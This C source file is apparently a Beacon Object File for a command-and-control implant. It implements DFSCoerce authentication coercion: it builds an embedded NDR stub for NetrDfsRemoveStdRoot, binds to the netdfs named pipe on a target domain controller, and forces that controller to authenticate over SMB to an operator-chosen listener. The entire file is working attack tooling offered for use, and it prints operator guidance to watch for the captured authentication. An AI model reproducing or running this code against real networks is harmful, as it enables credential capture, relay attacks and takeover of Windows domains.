/*
 * bof-dfscoerce <target> <listener> [share]
 *
 * MS-DFSNM coercion through NetrDfsRemoveStdRoot (opnum 13) on the netdfs
 * named pipe.  The server is asked to remove the stand-alone namespace named
 * <share> from <listener>, which makes it authenticate to the listener SMB
 * service (DFSCoerce).
 *
 * The netdfs client stub is not exported by netapi32, so the small MIDL/NDR
 * descriptor for this one procedure is embedded below.  Only NDR32 is
 * advertised, which every supported Windows DFS server accepts.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

/* netdfs v3.0: 4fc742e0-4a10-11cf-8273-00aa004ae673 */
static const RPC_SYNTAX_IDENTIFIER dfs_ndr32 =
    {{0x8A885D04,0x1CEB,0x11C9,{0x9F,0xE8,0x08,0x00,0x2B,0x10,0x48,0x60}},{2,0}};

/* Minimal type format string: [in,string] WCHAR*. */
static const unsigned char dfs_type_fmt[] = {
    0x00, 0x00,          /* 0: padding short */
    0x11, 0x08,          /* 2: FC_RP [simple_pointer] */
    0x25, 0x5c,          /* 4: FC_C_WSTRING, FC_PAD */
    0x12, 0x08,          /* 6: FC_UP [simple_pointer] */
    0x25, 0x5c,          /* 8: FC_C_WSTRING, FC_PAD */
    0x5b                 /* 10: FC_END */
};

/* NetrDfsRemoveStdRoot procedure descriptor (opnum 13). */
static const unsigned char dfs_proc_fmt[] = {
    0x00, 0x48,
    0x00, 0x00, 0x00, 0x00,          /* old flags */
    0x0d, 0x00,                      /* proc num 13 */
    0x28, 0x00,                      /* stack size */
    0x32, 0x00,                      /* FC_BIND_PRIMITIVE */
    0x00, 0x00,                      /* stack offset */
    0x08, 0x00,
    0x08, 0x00,
    0x46, 0x04,                      /* has return, 4 params */
    0x0a, 0x01,                      /* ext flags */
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x0b, 0x01, 0x08, 0x00, 0x04, 0x00,  /* ServerName */
    0x0b, 0x01, 0x10, 0x00, 0x04, 0x00,  /* RootShare  */
    0x48, 0x00, 0x18, 0x00, 0x08, 0x00,  /* ApiFlags   */
    0x70, 0x00, 0x20, 0x00, 0x08, 0x00   /* return     */
};

static const unsigned short dfs_offsets[] = { 0 };

static MIDL_STUB_DESC dfs_stub;
static MIDL_STUBLESS_PROXY_INFO dfs_proxy;
static MIDL_SYNTAX_INFO dfs_syntax;
static RPC_CLIENT_INTERFACE dfs_iface;

static void *__RPC_API dfs_alloc(size_t n)
{
    return KERNEL32$VirtualAlloc(NULL, n, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
}

static void __RPC_API dfs_free(void *p)
{
    if (p) KERNEL32$VirtualFree(p, 0, MEM_RELEASE);
}

static void dfs_init(void)
{
    bof_memzero(&dfs_stub, sizeof(dfs_stub));
    bof_memzero(&dfs_proxy, sizeof(dfs_proxy));
    bof_memzero(&dfs_syntax, sizeof(dfs_syntax));
    bof_memzero(&dfs_iface, sizeof(dfs_iface));

    dfs_syntax.TransferSyntax = dfs_ndr32;
    dfs_syntax.ProcString = (PFORMAT_STRING)dfs_proc_fmt;
    dfs_syntax.FmtStringOffset = dfs_offsets;
    dfs_syntax.TypeString = (PFORMAT_STRING)dfs_type_fmt;

    dfs_proxy.pStubDesc = &dfs_stub;
    dfs_proxy.ProcFormatString = (PFORMAT_STRING)dfs_proc_fmt;
    dfs_proxy.FormatStringOffset = dfs_offsets;
    dfs_proxy.pTransferSyntax = (PRPC_SYNTAX_IDENTIFIER)&dfs_ndr32;
    dfs_proxy.nCount = 1;
    dfs_proxy.pSyntaxInfo = &dfs_syntax;

    dfs_iface.Length = sizeof(dfs_iface);
    dfs_iface.InterfaceId.SyntaxGUID.Data1 = 0x4fc742e0;
    dfs_iface.InterfaceId.SyntaxGUID.Data2 = 0x4a10;
    dfs_iface.InterfaceId.SyntaxGUID.Data3 = 0x11cf;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[0] = 0x82;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[1] = 0x73;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[2] = 0x00;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[3] = 0xaa;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[4] = 0x00;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[5] = 0x4a;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[6] = 0xe6;
    dfs_iface.InterfaceId.SyntaxGUID.Data4[7] = 0x73;
    dfs_iface.InterfaceId.SyntaxVersion.MajorVersion = 3;
    dfs_iface.InterfaceId.SyntaxVersion.MinorVersion = 0;
    dfs_iface.TransferSyntax = dfs_ndr32;
    dfs_iface.InterpreterInfo = &dfs_proxy;
    dfs_iface.Flags = 0x02000000;

    dfs_stub.RpcInterfaceInformation = &dfs_iface;
    dfs_stub.pfnAllocate = dfs_alloc;
    dfs_stub.pfnFree = dfs_free;
    dfs_stub.pFormatTypes = dfs_type_fmt;
    dfs_stub.fCheckBounds = 1;
    dfs_stub.Version = 0x60001;
    dfs_stub.MIDLVersion = 0x8010274;
    dfs_stub.mFlags = 0x2000001;
    dfs_stub.ProxyServerInfo = &dfs_proxy;
}

static NET_API_STATUS dfs_remove_std_root(RPC_BINDING_HANDLE binding,
                                          wchar_t *server, wchar_t *share)
{
    CLIENT_CALL_RETURN ret;
    ret = RPCRT4$NdrClientCall3(&dfs_proxy, 0, NULL, binding,
                                server, share, (unsigned long)0);
    return (NET_API_STATUS)ret.Simple;
}

void go(char *args, int alen)
{
    datap parser;
    char *target, *listener, *sharearg = "share";
    int tlen = 0, llen = 0, slen = 0;
    wchar_t wserver[256], wshare[256];
    RPC_CSTR binding_str = NULL;
    RPC_BINDING_HANDLE binding = NULL;
    RPC_STATUS st;
    NET_API_STATUS ns;

    BeaconDataParse(&parser, args, alen);
    target   = BeaconDataExtract(&parser, &tlen);
    listener = BeaconDataExtract(&parser, &llen);
    sharearg = BeaconDataExtract(&parser, &slen);
    if (!target || !target[0] || !listener || !listener[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: dfscoerce <target-dc> <listener-ip> [share]\n");
        return;
    }
    if (!sharearg || !sharearg[0]) sharearg = "share";

    BeaconPrintf(CALLBACK_OUTPUT, "================ DFS coercion ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target=%s listener=%s share=%s\n",
                 target, listener, sharearg);

    bof_a2w(listener, wserver, 256);
    bof_a2w(sharearg, wshare, 256);

    dfs_init();

    st = RPCRT4$RpcStringBindingComposeA(NULL, (RPC_CSTR)"ncacn_np",
                                         (RPC_CSTR)target,
                                         (RPC_CSTR)"\\pipe\\netdfs",
                                         NULL, &binding_str);
    if (st != RPC_S_OK) {
        bof_error_rpc("RpcStringBindingCompose(ncacn_np)", st,
                      "cannot build the netdfs binding");
        return;
    }
    st = RPCRT4$RpcBindingFromStringBindingA(binding_str, &binding);
    RPCRT4$RpcStringFreeA(&binding_str);
    if (st != RPC_S_OK || !binding) {
        bof_error_rpc("RpcBindingFromStringBinding(netdfs)", st,
                      "SMB/RPC to \\pipe\\netdfs failed; check port 445 and credentials");
        return;
    }

    ns = dfs_remove_std_root(binding, wserver, wshare);
    if (ns == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] NetrDfsRemoveStdRoot returned ERROR_SUCCESS\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] watch the listener for an SMB authentication from %s\n",
                     target);
    } else {
        bof_error_netapi("NetrDfsRemoveStdRoot", ns,
                         "the DC rejected the namespace removal; coercion may not have fired");
        bof_error_context("listener", listener);
        bof_error_context("share", sharearg);
    }

    RPCRT4$RpcBindingFree(&binding);
}
